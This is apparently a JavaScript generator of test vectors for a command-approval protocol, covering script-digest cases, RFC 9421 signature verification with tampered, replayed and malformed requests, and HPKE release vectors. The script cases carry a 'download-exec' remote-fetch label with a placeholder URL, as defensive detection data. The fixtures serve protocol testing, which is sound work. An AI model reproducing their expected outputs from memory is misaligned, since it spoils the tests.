    if (!o || o.refused) continue;
    outcomes.set(name, { c, o });
    check(`script-digest-v2 ${name}: formula composed independently agrees`, hex(await manualV2(c)) === hex(o.digestInput));
    const flat = c.files;
    const v1Facts = await pp.scriptFacts(flat);
    check(`script-digest-v2 ${name}: the fact is the v1 fact over the whole set`, JSON.stringify(o.facts) === JSON.stringify(v1Facts) && factRe.test(o.facts[0][1]));
    if (v1Digest.has(name)) check(`script-digest-v2 ${name}: digestInput differs from the v1 digestInput`, hex(o.digestInput) !== v1Digest.get(name));
    const files = [];
    for (const f of c.files) files.push({ pathHex: hex(f.path), role: f.role, kind: f.ckind, binding: { 1: "content", 0: "over", 2: "unreadable" }[pp.scriptBinding(f)], recordHex: hex(await v2.scriptFileBytesV2(f)) });
    out.push({
      name,
      ...inputJsonV2(x),
      expect: {
        files,
        inline: c.inline,
        unresolved: c.unresolved.map((u) => ({ pathHex: hex(u.path), why: u.why })),
        remote: c.remote.map((r) => ({ fileHex: hex(r.file), line: r.line, kind: r.kind, target: r.target })),
        facts: o.facts,
        digestInput: hex(o.digestInput),
      },
    });
  }
  // Each bound element changes digestInput on its own.
  {
    const base = v2.canonicalV2(v3.input);
    const d0 = hex((await v2.scriptOutcomeV2(base)).digestInput);
    const variants = [
      ["role (the argument file followed as an import instead)", { ...v3.input, args: [], imports: [...v3.input.imports, ...v3.input.args] }],
      ["kind of the argument file", { ...v3.input, args: [{ ...v3.input.args[0], ckind: "binary" }] }],
      ["an unresolved entry's why", { ...v3.input, unresolved: [{ ...v3.input.unresolved[0], why: "outside" }] }],
      ["an unresolved entry added", { ...v3.input, unresolved: [...v3.input.unresolved, { path: utf8("~other/x.sh"), why: "dynamic" }] }],
      ["a remote entry's line", { ...v3.input, remote: [{ ...v3.input.remote[0], line: 5 }] }],
      ["a remote entry's target", { ...v3.input, remote: [{ ...v3.input.remote[0], target: "https://get.example.invalid/other.sh" }] }],
      ["a remote entry's kind", { ...v3.input, remote: [{ ...v3.input.remote[0], kind: "download-exec" }] }],
      ["an inline index", { ...v3.input, inline: [2] }],
    ];
    for (const [what, x] of variants) {
      const o = await v2.scriptOutcomeV2(v2.canonicalV2(x));
      check(`script-digest-v2: changing ${what} changes digestInput`, o && !o.refused && hex(o.digestInput) !== d0);
    }
    const i1 = await v2.scriptOutcomeV2(v2.canonicalV2({ ...v3.input, argc: 4, inline: [2] }));
    const i2 = await v2.scriptOutcomeV2(v2.canonicalV2({ ...v3.input, argc: 4, inline: [3] }));
    check("script-digest-v2: changing an inline index changes digestInput", i1 && i2 && hex(i1.digestInput) !== hex(i2.digestInput));
  }
  {
    const o = outcomes.get("imports are sorted by path bytes and unique; an import equal to the program or an argument file is dropped");
    check("script-digest-v2: imports deduplicated against the program and the arguments, sorted", o && o.c.files.map((f) => `${f.role}:${new TextDecoder().decode(f.path)}`).join(",") === "program:/usr/bin/bash,argument:/w/a.sh,import:/w/m.sh,import:/w/z.sh");
    const u = outcomes.get("every unresolved why, sorted by path bytes then why");
    check("script-digest-v2: the unresolved list is sorted by (path, why) and names every why", u && JSON.stringify(u.c.unresolved.map((x) => x.why).sort()) === JSON.stringify([...v2.UNRESOLVED_WHY].sort()) && u.c.unresolved.map((x) => new TextDecoder().decode(x.path) + " " + x.why).join("|") === "$X dynamic|/etc/profile outside|/w/b.sh count|/w/b.sh size|/w/deep/d.sh depth|/w/locked.sh unreadable");
    const r = outcomes.get("every remote kind, sorted by file bytes, line, kind, target");
    check("script-digest-v2: every remote kind appears", r && v2.REMOTE_KINDS.length === 9 && v2.REMOTE_KINDS.every((k) => r.c.remote.some((x) => x.kind === k)));
    check("script-digest-v2: the remote list is sorted", r && r.c.remote.every((x, i, a) => i === 0 || v2.compareRemote(a[i - 1], x) < 0));
    const t = outcomes.get("a text program exec'd directly (#! script)");
    check("script-digest-v2: a #! program is text", t && t.c.files[0].ckind === "text");
    check("script-digest-v2: an ELF argument is binary, a NUL in the first 8 KiB is binary", ["a binary argument file (ELF header)", "a binary argument file (NUL in the first 8 KiB)"].every((n) => outcomes.get(n)?.c.files[1].ckind === "binary"));
    const h = outcomes.get("an import over 256 MiB is bound by size only and counted in the fact");
    check("script-digest-v2: an over-limit import is counted in the fact", h && h.o.facts[0][1].startsWith("3 files, program ") && h.o.facts[0][1].endsWith(" (1 not bound: over 256 MiB)"));
  }
  // classification of content (pp's kind; the server classifies sent content the same way)
  const classify = [
    ["plain text", S("echo hi\n"), "text"],
    ["empty file", new Uint8Array(0), "text"],
    ["ELF header", concat(Uint8Array.of(0x7f, 0x45, 0x4c, 0x46), S("rest")), "binary"],
    ["Mach-O 32-bit, big-endian magic", concat(Uint8Array.of(0xfe, 0xed, 0xfa, 0xce), S("rest")), "binary"],
    ["Mach-O 64-bit, big-endian magic", concat(Uint8Array.of(0xfe, 0xed, 0xfa, 0xcf), S("rest")), "binary"],
    ["Mach-O 32-bit, little-endian magic", concat(Uint8Array.of(0xce, 0xfa, 0xed, 0xfe), S("rest")), "binary"],
    ["Mach-O 64-bit, little-endian magic", concat(Uint8Array.of(0xcf, 0xfa, 0xed, 0xfe), S("rest")), "binary"],
    ["fat Mach-O magic", concat(Uint8Array.of(0xca, 0xfe, 0xba, 0xbe), S("rest")), "binary"],
    ["fat Mach-O 64 magic", concat(Uint8Array.of(0xca, 0xfe, 0xba, 0xbf), S("rest")), "binary"],
    ["NUL at offset 8191 (inside the first 8 KiB)", concat(new Uint8Array(8191).fill(0x61), Uint8Array.of(0)), "binary"],
    ["NUL at offset 8192 (after the first 8 KiB)", concat(new Uint8Array(8192).fill(0x61), Uint8Array.of(0)), "text"],
    ["a #! start wins over a NUL in the first 8 KiB (a script with an appended payload is still a script)", concat(S("#!/bin/sh\nexit 0\n"), Uint8Array.of(0, 1, 2)), "text"],
    ["a three-byte ELF prefix is not the magic", Uint8Array.of(0x7f, 0x45, 0x4c), "text"],
  ];
  for (const [name, bytes, want] of classify) check(`script-digest-v2 classify ${name}: ${want}`, v2.classifyContent(bytes) === want);
  // Refusals: v1's, for the same reasons (the program is not bound by content).
  const refusedOut = [];
  for (const [name, program, args, reason] of refusals) {
    const x = IN(program, args);
    const o = await v2.scriptOutcomeV2(v2.canonicalV2(x));
    check(`script-digest-v2 refusal ${name}: refused with "${reason}"`, o && o.refused === reason);
    refusedOut.push({ name: `v1: ${name}`, ...inputJsonV2(x), reason });
  }
  // malformed: review members the server refuses before comparing digestInput (each one change to the wire scenario's).
  const malformedOut = [];
  {
    const sc = v3ScriptInput();
    const good = await v2.reviewMember(v2.canonicalV2(sc.input));
    const bind = { cwd: sc.cwd, program: "/usr/bin/bash", argv: sc.argv };
    let base = null;
    try {
      base = await v2.readReview(good, bind);
    } catch {}
    const want = await v2.scriptOutcomeV2(v2.canonicalV2(sc.input));
    check("script-digest-v2 malformed: the unchanged wire scenario is read and recomputes", base !== null && hex(base.digestInput) === hex(want.digestInput));
    const F = (i, patch) => ({ ...good, files: good.files.map((f, j) => (j === i ? { ...f, ...patch } : f)) });
    const { sha256: _s, ...argNoSha } = good.files[1];
    const { remote: _r, ...noRemote } = good;
    const big = "/" + "a".repeat(4096);
    // Records for the bound cases: an empty binary file bound by content.
    const EMPTY_SHA = hex(await sha256(new Uint8Array(0)));
    const rec = (path, role) => ({ path: b64url(utf8(path)), real: b64url(utf8(path)), role, size: "0", x: false, kind: "binary", binding: "content", sha256: EMPTY_SHA });
    const site = (n) => `${sc.cwd}/${n}`;
    const names = (n, p) => Array.from({ length: n }, (_, i) => `${p}${String(i).padStart(3, "0")}`);
    const argvN = (list) => ({ ...bind, argv: ["bash", ...list] });
    const prog = good.files[0];
    const BAD = "!"; // not base64url: refusing it would give another reason, so a cap must be checked before decoding
    const bigImport = utf8("a".repeat(v2.LIMITS_V2.contentBytes - Number(good.files[1].size) + 1));
    const remoteAt = (line, extra = {}) => ({ ...good.remote[0], line, ...extra });
    const malformed = [
      ["inline index 0 (argv[0] is the program)", { ...good, inline: [0] }, "inline: index outside 1..argc-1"],
      ["inline index equal to argc", { ...good, inline: [3] }, "inline: index outside 1..argc-1"],
      ["inline indices not ascending", { ...good, inline: [2, 1] }, "inline: not ascending or duplicate"],
      ["inline index repeated", { ...good, inline: [1, 1] }, "inline: not ascending or duplicate"],
      ["unresolved why outside the list", { ...good, unresolved: [{ ...good.unresolved[0], why: "missing" }] }, "unresolved: bad why"],
      ["unresolved entry repeated", { ...good, unresolved: [good.unresolved[0], good.unresolved[0]] }, "unresolved: not sorted or duplicate"],
      ["remote kind outside the list", { ...good, remote: [{ ...good.remote[0], kind: "curl" }] }, "remote: bad kind"],
      ["remote target with two consecutive spaces", { ...good, remote: [{ ...good.remote[0], target: "a  b" }] }, "remote: bad target"],
      ["remote target with an escape character", { ...good, remote: [{ ...good.remote[0], target: "a\u001bb" }] }, "remote: bad target"],
      ["remote target of 513 characters", { ...good, remote: [{ ...good.remote[0], target: "a".repeat(513) }] }, "remote: bad target"],
      ["remote line 0", { ...good, remote: [{ ...good.remote[0], line: 0 }] }, "remote: bad line"],
      ["an import before an argument file", { ...good, files: [good.files[0], good.files[2], good.files[1]] }, "files: roles out of order"],
      ["two program records", { ...good, files: [good.files[0], { ...good.files[1], role: "program" }, good.files[2]] }, "files: one program"],
      ["an import with an argument file's path", F(2, { path: good.files[1].path }), "files: a path repeats an earlier one"],
      ["the program record is not binding.program", F(0, { path: b64url(utf8("/bin/bash")) }), "review: the program record is not binding.program"],
      ["an argument record that is not an argv path", { ...F(1, { path: b64url(utf8("/home/dev/site/other.sh")) }), remote: [remoteAt(4, { file: b64url(utf8("/home/dev/site/other.sh")) })] }, "review: an argument record is not an argv path"],
      ["bound by content without sha256", { ...good, files: [good.files[0], argNoSha, good.files[2]] }, "review: sha256 iff bound by content"],
      ["binding over for a small file", F(0, { binding: "over", sha256: undefined }), "review: binding does not match size"],
      ["content on a binary record", F(0, { content: b64url(utf8("x")) }), "review: content only for a text file bound by content"],
      ["content shorter than size", F(1, { size: String(Number(good.files[1].size) + 1) }), "review: content size"],
      ["an unknown file member", F(1, { mode: "0755" }), "review: file members"],
      ["a path in padded base64url", F(2, { path: good.files[2].path + "=" }), "bad base64url"],
      ["a size with a leading zero", F(2, { size: "0" + good.files[2].size }), "review: size"],
      ["a path over 4096 bytes", { ...good, unresolved: [{ path: b64url(utf8(big)), why: "dynamic" }] }, "unresolved: bad path"],
      ["the remote member missing", noRemote, "review: members"],
      // vocabulary: an inherited property name is not a role or a kind
      ...["constructor", "__proto__", "toString", "valueOf", "script"].map((role) => [`role ${JSON.stringify(role)}`, F(2, { role }), "review: file field"]),
      ...["constructor", "__proto__", "toString", "data"].map((kind) => [`kind ${JSON.stringify(kind)}`, F(1, { kind }), "review: file field"]),
      ["binding outside the list", F(2, { binding: "hash" }), "review: file field"],
      ["x a number", F(2, { x: 1 }), "review: file field"],
      // count caps, each with a later element that does not decode: the cap is checked first
      ["289 file records (at most 288)", { ...good, files: [prog, ...Array.from({ length: 287 }, () => good.files[2]), { ...good.files[2], path: BAD }] }, "review: file count"],
      ["256 argument files (at most 255)", { ...good, files: [prog, ...names(256, "f").map((n) => rec(site(n), "argument"))], unresolved: [], remote: [] }, "files: over 255 arguments", argvN(names(256, "f"))],
      ["33 imports (at most 32)", { ...good, files: [prog, good.files[1], ...names(33, "lib/i").map((n) => rec(site(n), "import"))], unresolved: [], remote: [] }, "files: over 32 imports"],
      ["17 inline indices (at most 16)", { ...good, inline: Array.from({ length: 17 }, (_, i) => i + 1), unresolved: [{ path: BAD, why: "dynamic" }] }, "inline: over 16", argvN(names(17, "c"))],
      ["65 unresolved entries (at most 64)", { ...good, unresolved: [...names(64, "$V").map((n) => ({ path: b64url(utf8(n)), why: "dynamic" })), { path: BAD, why: "dynamic" }] }, "unresolved: over 64"],
      ["65 remote entries (at most 64)", { ...good, remote: [...Array.from({ length: 64 }, (_, i) => remoteAt(i + 1)), remoteAt(65, { file: BAD })] }, "remote: over 64"],
      [
        "decoded content one byte over 1 MiB in total",
        F(2, { size: String(bigImport.length), sha256: hex(await sha256(bigImport)), content: b64url(bigImport) }),
        "review: content over 1 MiB in total",
      ],
      // order and repeats
      ["two argument files out of order", { ...good, files: [prog, rec(site("b.sh"), "argument"), rec(site("a.sh"), "argument")], unresolved: [], remote: [] }, "files: not sorted or duplicate", argvN(["a.sh", "b.sh"])],
      ["an argument file repeated", { ...good, files: [prog, rec(site("a.sh"), "argument"), rec(site("a.sh"), "argument")], unresolved: [], remote: [] }, "files: not sorted or duplicate", argvN(["a.sh"])],
      ["two imports out of order", { ...good, files: [prog, good.files[1], rec(site("lib/z.sh"), "import"), rec(site("lib/m.sh"), "import")] }, "files: not sorted or duplicate"],
      ["unresolved entries out of order", { ...good, unresolved: [{ path: b64url(utf8("$Z")), why: "dynamic" }, { path: b64url(utf8("$A")), why: "dynamic" }] }, "unresolved: not sorted or duplicate"],
      ["remote entries out of order", { ...good, remote: [remoteAt(5), remoteAt(4)] }, "remote: not sorted or duplicate"],
      ["a remote entry repeated", { ...good, remote: [remoteAt(4), remoteAt(4)] }, "remote: not sorted or duplicate"],
      // types
      ["files not an array", { ...good, files: {} }, "review: files is not an array"],
      ["an inline index as a string", { ...good, inline: ["1"] }, "inline: index outside 1..argc-1"],
      ["a remote line of 1.5", { ...good, remote: [remoteAt(1.5)] }, "remote: bad line"],
      ["a size as a number", F(2, { size: 30 }), "review: size"],
      ["a sha256 in upper case", F(0, { sha256: good.files[0].sha256.toUpperCase() }), "review: sha256"],
      ["a path as a number", F(2, { path: 7 }), "bad base64url"],
      ["a real over 4096 bytes", F(2, { real: b64url(utf8(big)) }), "files: bad real"],
      ["a remote target as a number", { ...good, remote: [remoteAt(4, { target: 7 })] }, "remote: bad target"],
      ["an unresolved why as a number", { ...good, unresolved: [{ ...good.unresolved[0], why: 1 }] }, "unresolved: bad why"],
      ["an unknown member in an unresolved entry", { ...good, unresolved: [{ ...good.unresolved[0], note: "x" }] }, "review: unresolved members"],
      ["an unknown member in a remote entry", { ...good, remote: [remoteAt(4, { note: "x" })] }, "review: remote members"],
      // a remote line names a file of the set
      ["a remote entry in a file outside the set", { ...good, remote: [remoteAt(4, { file: b64url(utf8("/nowhere/else.sh")) })] }, "remote: file not in the set"],
    ];
    for (const [name, review, want, caseBind = bind] of malformed) {
      const r = JSON.parse(JSON.stringify(review));
      let reason = null;
      try {
        await v2.readReview(r, caseBind);
      } catch (e) {
        reason = e.message;
      }
      check(`script-digest-v2 malformed ${name}: refused with "${want}" (got ${JSON.stringify(reason)})`, reason === want);
      malformedOut.push({ name, ...caseBind, review: r, refused: true, reasonForHumans: reason });
    }
  }
  return {
    ...header(
      "PROTOCOL.md §10.3 (script provider version 2, revision 3)",
      "Version 2 of the script provider. Inputs as pp found them: argc, the program, the argument files in argv order (possibly repeated), the followed import files (any order, possibly repeated), the inline argv indices, the unresolved list and the remote list. Each file carries v1's fields (pathHex normative, realHex, size, executable; read is v1's kind: file or unreadable; contentHex where pp read it) and kind: text or binary. The set is the program (role 0x00), then the argument files unique by path bytes without the program's path, sorted by path bytes (role 0x01), then the imports unique by path bytes without any earlier path, sorted by path bytes (role 0x02); at most 255 argument files and 32 imports. Each record is LP(path) ‖ LP(real) ‖ role ‖ x ‖ U64(size) ‖ k ‖ tag [‖ LP(SHA-256)], x and tag as v1, k = 0x01 text, 0x00 binary. Inline indices ascending, unique, each at least 1 and below argc, at most 16. unresolved: { path bytes, why } sorted by path bytes then why, unique, why one of the listed values, at most 64. remote: { file bytes, line, kind, target } sorted by file bytes, line, kind, target (byte order), unique, kind one of the listed values, target clean ASCII of 1 to 512 characters, at most 64. Paths at most 4096 bytes. digestInput = SHA-256(LP(domain) ‖ U32(n) ‖ records ‖ U32(i) ‖ U32(index)… ‖ U32(u) ‖ (LP(path) ‖ LP(why))… ‖ U32(r) ‖ (LP(file) ‖ U32(line) ‖ LP(kind) ‖ LP(target))…). The fact is v1's, counted over the whole set. classify: kind from content: an ELF, Mach-O or fat Mach-O magic is binary; else a #! start is text; else a NUL byte in the first 8192 bytes is binary; else text. refusals: as v1, the program not bound by content. Every remote entry's file is the path of a record of the set. malformed: review members (the approvals body, wire/approvals-v3.json) that the server refuses as invalid_request before comparing digestInput, each a change to the wire scenario's member (some with their own argv), with the binding's cwd, program and argv. The reader checks the four list counts (files 1 to 288, inline 16, unresolved 64, remote 64) before it decodes any element, and the running content total before it decodes a content; a role, kind or binding is one of the listed strings (an own value, never an inherited property name). reasonForHumans gives the reference reader's reason.",
      { domain: v2.SCRIPT_V2_DOMAIN, why: v2.UNRESOLVED_WHY, remoteKinds: v2.REMOTE_KINDS, roles: ["program", "argument", "import"] },
    ),
    cases: out,
    classify: classify.map(([name, bytes, kind]) => ({ name, contentHex: hex(bytes), kind })),
    refusals: refusedOut,
    malformed: malformedOut,
  };
}

// ---------------------------------------------------------------- the revision 3 scenario (request-digest.json, wire/approvals-v3.json)

const V3_INTENT = "Deploys the site build to staging";

/** A binding with no /Users path: bash deploy.sh staging, git and script (v2) providers, one variable, the intent. */
async function v3Scenario(keys, rcpt, tweak = (x) => x) {
  const { cwd, argv, input } = v3ScriptInput();
  const c = v2.canonicalV2(tweak(input));
  const o = await v2.scriptOutcomeV2(c);
  const git = await gitScenario();
  const binding = {
    deviceId: keys[0].deviceId,
    recipientKey: rcpt.pk,
    cwd,
    program: "/usr/bin/bash",
    argv,
    env: [{ name: "DEPLOY_TOKEN", ref: "site-deploy", field: "credential" }],
    passEnv: [],
    context: [git, { name: "script", status: "collected", digestInput: o.digestInput, facts: o.facts }],
    intent: V3_INTENT,
  };
  return { binding, canonical: c, outcome: o, review: await v2.reviewMember(c) };
}

// ---------------------------------------------------------------- signature.json

async function signatureCases(keys) {
  const [k1, k2, k3] = keys;
  const nonce = async (label) => b64url(await labelBytes(`papers-please pp TEST nonce ${label}`, 16));

  async function signRequest({ key, method = "POST", authority = AUTHORITY, path, body, created, nonceValue, components, alg, tag, order, extra }) {
    const cd = await sig.contentDigest(body);
    const params = sig.signatureParams({ created, nonce: nonceValue, keyid: key.deviceId, components, alg, tag, order });
    const base = sig.signatureBase(sig.componentValues({ method, authority, path, contentDigest: cd, extra }), params, components);
    const s = await sig.sign(key.d, base);
    check(`signature over "${path}" verifies with WebCrypto`, await p256.webcryptoVerify(key.publicKey, s, utf8(base)));
    check(`signature over "${path}" is low-S`, p256.isLowS(s));
    return { contentDigest: cd, signatureParams: params, signatureBase: base, signatureInput: `pp=${params}`, signature: `pp=:${b64(s)}:`, sigBytes: s };
  }

  const body1 = JSON.stringify({ approvalId: APPROVAL_ID, waitMs: 25000 });
  const signing = [];
  const s1 = { key: k1, path: BASE_PATH + "approvals/get", body: utf8(body1), created: NOW, nonceValue: await nonce("1") };
  const s2 = { key: k1, authority: "127.0.0.1:8787", path: BASE_PATH + "approvals/get", body: utf8(body1), created: NOW, nonceValue: await nonce("2") };
  const s3 = { key: k2, path: BASE_PATH + "release", body: utf8(JSON.stringify({ approvalId: APPROVAL_ID })), created: NOW - 30, nonceValue: await nonce("3") };
  for (const [name, s] of [
    ["approvals/get on the test authority", s1],
    ["authority with a non-443 port", s2],
    ["second test key", s3],
  ]) {
    const r = await signRequest(s);
    signing.push({
      name,
      key: s.key.id,
      input: { method: "POST", authority: s.authority ?? AUTHORITY, path: s.path, bodyText: new TextDecoder().decode(s.body), created: s.created, nonce: s.nonceValue },
      expect: { contentDigest: r.contentDigest, signatureBase: r.signatureBase, signatureInput: r.signatureInput, signature: r.signature },
    });
  }

  // Verification cases: a request as the server receives it.
  const verification = [];
  const good = await signRequest(s1);
  const req = (over = {}) => ({
    method: "POST",
    authority: AUTHORITY,
    path: s1.path,
    query: null,
    headers: { "content-digest": good.contentDigest, "signature-input": good.signatureInput, signature: good.signature },
    bodyText: body1,
    ...over,
  });
  const STEP = { method_not_allowed: 1, query_not_allowed: 2, missing_header: 3, bad_signature_input: 4, stale: 5, unknown_key: 6, bad_content_digest: 7, bad_signature: 8, replayed_nonce: 9 };
  const V = (name, request, expect, opts = {}) =>
    verification.push({
      name,
      now: opts.now ?? NOW,
      enrolledKeys: opts.enrolled ?? [k1.id, k2.id],
      seenNonces: opts.seen ?? [],
      request,
      expect: expect.ok ? expect : { ...expect, step: STEP[expect.error] },
    });

  V("valid request", req(), { ok: true, keyid: k1.deviceId });
  V("created 60 s in the past is accepted", req(), { ok: true, keyid: k1.deviceId }, { now: NOW + 60 });
  V("created 60 s in the future is accepted", req(), { ok: true, keyid: k1.deviceId }, { now: NOW - 60 });
  V("created 61 s in the past is stale", req(), { ok: false, error: "stale" }, { now: NOW + 61 });
  V("created 61 s in the future is stale", req(), { ok: false, error: "stale" }, { now: NOW - 61 });
  V("body tampered, digest header unchanged", req({ bodyText: body1.replace("25000", "25001") }), { ok: false, error: "bad_content_digest" });
  {
    const tampered = body1.replace("25000", "24999");
    const cd = await sig.contentDigest(utf8(tampered));
    V("body and digest header both replaced", req({ bodyText: tampered, headers: { ...req().headers, "content-digest": cd } }), { ok: false, error: "bad_signature" });
  }
  V("path tampered", req({ path: BASE_PATH + "approvals/cancel" }), { ok: false, error: "bad_signature" });
  V("authority changed (replay to another tenant host)", req({ authority: "other-tenant.invalid" }), { ok: false, error: "bad_signature" });
  V("authority with an explicit :443 is not the canonical form", req({ authority: AUTHORITY + ":443" }), { ok: false, error: "bad_signature" });
  V("method GET", req({ method: "GET" }), { ok: false, error: "method_not_allowed" });
  V("any query string, even empty", req({ query: "" }), { ok: false, error: "query_not_allowed" });
  V("missing Content-Digest", req({ headers: { "signature-input": good.signatureInput, signature: good.signature } }), { ok: false, error: "missing_header" });
  V("missing Signature", req({ headers: { "content-digest": good.contentDigest, "signature-input": good.signatureInput } }), { ok: false, error: "missing_header" });
  V("Content-Digest with sha-512", req({ headers: { ...req().headers, "content-digest": "sha-512=:" + b64(new Uint8Array(64)) + ":" } }), { ok: false, error: "bad_content_digest" });

  // Profile violations, each correctly signed by an enrolled key: only the profile check refuses them.
  async function profileCase(name, over) {
    const r = await signRequest({ ...s1, ...over });
    V(name, req({ headers: { "content-digest": r.contentDigest, "signature-input": r.signatureInput, signature: r.signature } }), { ok: false, error: "bad_signature_input" });
  }
  await profileCase("components reordered", { components: ['"@authority"', '"@method"', '"@path"', '"content-digest"'] });
  await profileCase("extra component content-type", {
    components: [...sig.COMPONENTS, '"content-type"'],
    extra: { '"content-type"': "application/json" },
  });
  await profileCase("component @authority missing", { components: ['"@method"', '"@path"', '"content-digest"'] });
  await profileCase("wrong alg", { alg: "ecdsa-p384-sha384" });
  await profileCase("wrong tag", { tag: "papers-please-device-v2" });
  await profileCase("parameters reordered", { order: ["created", "keyid", "nonce", "alg", "tag"] });
  await profileCase("nonce of 15 bytes", { nonceValue: b64url(await labelBytes("short nonce", 15)) });
  {
    const extraLabel = `${good.signatureInput}, sig2=("@method");created=${NOW}`;
    V("a second signature label", req({ headers: { ...req().headers, "signature-input": extraLabel } }), { ok: false, error: "bad_signature_input" });
    V("label other than pp in Signature", req({ headers: { ...req().headers, signature: good.signature.replace(/^pp=/, "sig1=") } }), { ok: false, error: "bad_signature" });
  }
  {
    const hs = p256.highS(good.sigBytes);
    check("high-S variant verifies with WebCrypto (so the profile must refuse it)", await p256.webcryptoVerify(k1.publicKey, hs, utf8(good.signatureBase)));
    V("high-S form of a valid signature is refused", req({ headers: { ...req().headers, signature: `pp=:${b64(hs)}:` } }), { ok: false, error: "bad_signature" });
  }
  {
    const r = await signRequest({ ...s1, key: k3 });
    V("keyid of a key that is not enrolled", req({ headers: { "content-digest": r.contentDigest, "signature-input": r.signatureInput, signature: r.signature } }), { ok: false, error: "unknown_key" });
    // keyid names k2 (enrolled) but the signature is k1's over that base.
    const params = sig.signatureParams({ created: NOW, nonce: s1.nonceValue, keyid: k2.deviceId });
    const base = sig.signatureBase(sig.componentValues({ method: "POST", authority: AUTHORITY, path: s1.path, contentDigest: good.contentDigest }), params);
    const wrong = await sig.sign(k1.d, base);
    V("keyid of another enrolled key, signed by this one", req({ headers: { ...req().headers, "signature-input": `pp=${params}`, signature: `pp=:${b64(wrong)}:` } }), {
      ok: false,
      error: "bad_signature",
    });
  }
  V("nonce already seen for this key", req(), { ok: false, error: "replayed_nonce" }, { seen: [[k1.deviceId, s1.nonceValue, NOW]] });
  V("same nonce seen for another key is not a replay", req(), { ok: true, keyid: k1.deviceId }, { seen: [[k2.deviceId, s1.nonceValue, NOW]] });
  V("replay at now = created + 60 is still refused", req(), { ok: false, error: "replayed_nonce" }, { now: NOW + 60, seen: [[k1.deviceId, s1.nonceValue, NOW]] });
  V("replay at now = created + 61 is stale, not a replay", req(), { ok: false, error: "stale" }, { now: NOW + 61, seen: [[k1.deviceId, s1.nonceValue, NOW]] });

  // Malformed Signature values: never an exception, always bad_signature (step 8).
  {
    const sigB64 = good.signature.slice(4, -1);
    const raw = Buffer.from(sigB64, "base64");
    const flipped = sigB64.slice(0, 85) + String.fromCharCode(sigB64.charCodeAt(85) ^ 1) + "==";
    V("Signature with a non-canonical last base64 character", req({ headers: { ...req().headers, signature: `pp=:${flipped}:` } }), { ok: false, error: "bad_signature" });
    const withRS = (r, s2) => `pp=:${b64(concat(p256.intToBytes(r), p256.intToBytes(s2)))}:`;
    const rOk = p256.bytesToInt(raw.subarray(0, 32));
    const sOk = p256.bytesToInt(raw.subarray(32));
    V("r = 0", req({ headers: { ...req().headers, signature: withRS(0n, sOk) } }), { ok: false, error: "bad_signature" });
    V("s = 0", req({ headers: { ...req().headers, signature: withRS(rOk, 0n) } }), { ok: false, error: "bad_signature" });
    V("r = n", req({ headers: { ...req().headers, signature: withRS(p256.N, sOk) } }), { ok: false, error: "bad_signature" });
    V("r > n", req({ headers: { ...req().headers, signature: withRS((1n << 256n) - 1n, sOk) } }), { ok: false, error: "bad_signature" });
  }
  // Malformed Signature-Input parameters (step 4).
  {
    const si = good.signatureInput;
    V("created with a leading zero", req({ headers: { ...req().headers, "signature-input": si.replace(`created=${NOW}`, `created=0${NOW}`) } }), { ok: false, error: "bad_signature_input" });
    V("created with 16 digits", req({ headers: { ...req().headers, "signature-input": si.replace(`created=${NOW}`, `created=${"1".repeat(16)}`) } }), { ok: false, error: "bad_signature_input" });
    const lastSwap = (v, alt) => v.slice(0, -1) + alt;
    const n2 = lastSwap(s1.nonceValue, s1.nonceValue.endsWith("B") ? "C" : "B");
    V("nonce with a non-canonical last character", req({ headers: { ...req().headers, "signature-input": si.replace(s1.nonceValue, n2) } }), { ok: false, error: "bad_signature_input" });
    const kid2 = lastSwap(k1.deviceId, k1.deviceId.endsWith("B") ? "C" : "B");
    V("keyid with a non-canonical last character", req({ headers: { ...req().headers, "signature-input": si.replace(k1.deviceId, kid2) } }), { ok: false, error: "bad_signature_input" });
    V("Signature-Input sent twice and joined with a comma", req({ headers: { ...req().headers, "signature-input": `${si}, ${si}` } }), { ok: false, error: "bad_signature_input" });
  }

  // Run the JS verifier over every case.
  for (const c of verification) {
    const keysById = Object.fromEntries(keys.map((k) => [k.id, k]));
    const lookup = (kid) => {
      for (const id of c.enrolledKeys) if (keysById[id].deviceId === kid) return keysById[id].publicKey;
      return null;
    };
    // A nonce is retained until now > its created + 60.
    const seen = (kid, n) => c.seenNonces.some(([a, b, created]) => a === kid && b === n && c.now <= created + sig.WINDOW_SECONDS);
    let r;
    try {
      r = await sig.verify({ ...c.request, body: utf8(c.request.bodyText) }, c.now, lookup, seen);
    } catch (e) {
      r = { ok: false, error: `threw: ${e.message}` };
    }
    const got = r.ok ? { ok: true, keyid: r.keyid } : { ok: false, error: r.error, step: STEP[r.error] };
    check(`signature verification "${c.name}" gives ${JSON.stringify(c.expect)}`, JSON.stringify(got) === JSON.stringify(c.expect));
  }
  return {
    ...header(
      "PROTOCOL.md §9",
      "RFC 9421 profile. signing: request to Content-Digest, signature base, Signature-Input and Signature (RFC 6979 deterministic nonce, then low-S, so a deterministic signer reproduces the bytes; a randomised signer must instead verify). verification: a request as received, the clock (integer seconds), the enrolled test keys and the nonces already recorded as [keyid, nonce, created], to { ok, keyid } or { ok: false, error, step } (step = the §9.3 check that refuses). A recorded nonce is retained until now > created + 60. Header names are lower-case.",
      {
        authority: AUTHORITY,
        windowSeconds: sig.WINDOW_SECONDS,
        nonceRetention: "until now > created + 60",
        errorCodesInCheckOrder: [
          "method_not_allowed",
          "query_not_allowed",
          "missing_header",
          "bad_signature_input",
          "stale",
          "unknown_key",
          "bad_content_digest",
          "bad_signature",
          "replayed_nonce",
        ],
        keys: keys.map(keyJson),
      },
    ),
    signing,
    verification,
  };
}

// ---------------------------------------------------------------- hpke-rfc9180-a3.json

function hpkeA3() {
  return {
    ...header(
      "PROTOCOL.md §11; RFC 9180 Appendix A.3.1",
      "The DHKEM(P-256, HKDF-SHA256) / HKDF-SHA256 / AES-128-GCM mode_base entry of the CFRG test vectors, unchanged (hex). A single-shot open uses sequence 0 only.",
      { source: A3_SOURCE },
    ),
    vector: A3,
  };
}

// ---------------------------------------------------------------- hpke-release.json

async function hpkeRelease(keys, rcpt, scenario, server) {
  const k1 = keys[0];
  const approvalId = APPROVAL_ID;
  const requestDigest = scenario.requestDigest;
  const info = pp.releaseInfo(k1.deviceId, approvalId, requestDigest);
  const env = scenario.env;
  const plaintexts = {
    CLOUDFLARE_API_TOKEN: "TEST-VALUE-not-a-real-token-0123456789",
    CLOUDFLARE_ACCOUNT_ID: "TEST-account-0000000000000000",
  };
  const values = [];
  for (const m of env) {
    const ikmE = await labelBytes(`papers-please pp TEST HPKE ikmE ${m.name}`);
    const aad = pp.valueAad(m);
    const pt = utf8(plaintexts[m.name]);
    const { enc, ct } = await hpke.sealBase(rcpt.pk, info, aad, pt, ikmE);
